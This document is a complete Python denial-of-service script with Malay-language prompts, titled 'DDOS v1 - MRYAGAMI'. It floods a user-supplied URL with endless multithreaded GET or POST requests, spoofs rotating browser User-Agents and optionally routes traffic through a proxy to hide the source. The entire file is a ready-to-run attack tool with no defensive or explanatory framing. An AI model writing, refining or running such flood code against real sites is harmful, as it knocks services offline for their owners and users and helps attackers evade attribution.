import os
import sys
import time
import socket
import threading
import random
import requests
from urllib.parse import urlparse
from concurrent.futures import ThreadPoolExecutor

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

def banner():
    print("\033[31m" + """
    ╔════════════════════════════════════╗
    ║     DDOS v1 - MRYAGAMI             ║
    ║   HTTP Flood – DDOS                ║
    ╚════════════════════════════════════╝
    \033[0m""")

def http_flood():
    clear()
    banner()
    url = input("\033[33mMasukkan URL target (http:// atau https://): \033[0m")
    threads = int(input("\033[33mJumlah threads (500-5000): \033[0m") or 1000)
    duration = int(input("\033[33mBerapa saat nak jalan (0 = tak henti): \033[0m") or 0)
    use_post = input("\033[33mGuna POST request? (y/n): \033[0m").lower() == 'y'
    proxy = input("\033[33mGuna proxy? (http://ip:port atau kosongkan): \033[0m") or None

    proxies = {"http": proxy, "https": proxy} if proxy else None

    headers_base = {
        "User-Agent": "",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
        "Connection": "keep-alive",
    }

    def random_headers():
        ua_list = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 Safari/537.36",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
        ]
        headers = headers_base.copy()
        headers["User-Agent"] = random.choice(ua_list)
        return headers

    def attack():
        while True:
            try:
                headers = random_headers()
                if use_post:
                    requests.post(url, headers=headers, data={"flood": "darkhulk"}, proxies=proxies, timeout=5)
                else:
                    requests.get(url, headers=headers, proxies=proxies, timeout=5)
            except:
                pass

    print(f"\033[31mDARKHULK ATTACK STARTED → {url}\033[0m")
    print(f"Threads: {threads} | POST: {'Ya' if use_post else 'Tidak'} | Proxy: {proxy or 'Tiada'}")

    start_time = time.time()

    with ThreadPoolExecutor(max_workers=threads) as executor:
        for _ in range(threads):
            executor.submit(attack)

    if duration > 0:
        while time.time() - start_time < duration:
            time.sleep(1)
        print("\033[32mSerangan tamat selepas", duration, "saat.\033[0m")
    else:
        print("\033[31mSerangan berjalan tanpa henti (Ctrl+C untuk stop).\033[0m")
        while True:
            time.sleep(1)

if __name__ == "__main__":
    try:
        http_flood()
    except KeyboardInterrupt:
        print("\n\033[32mDDOS MRYAGAMI dihentikan. Selamat tinggal.\033[0m")
        sys.exit(0)
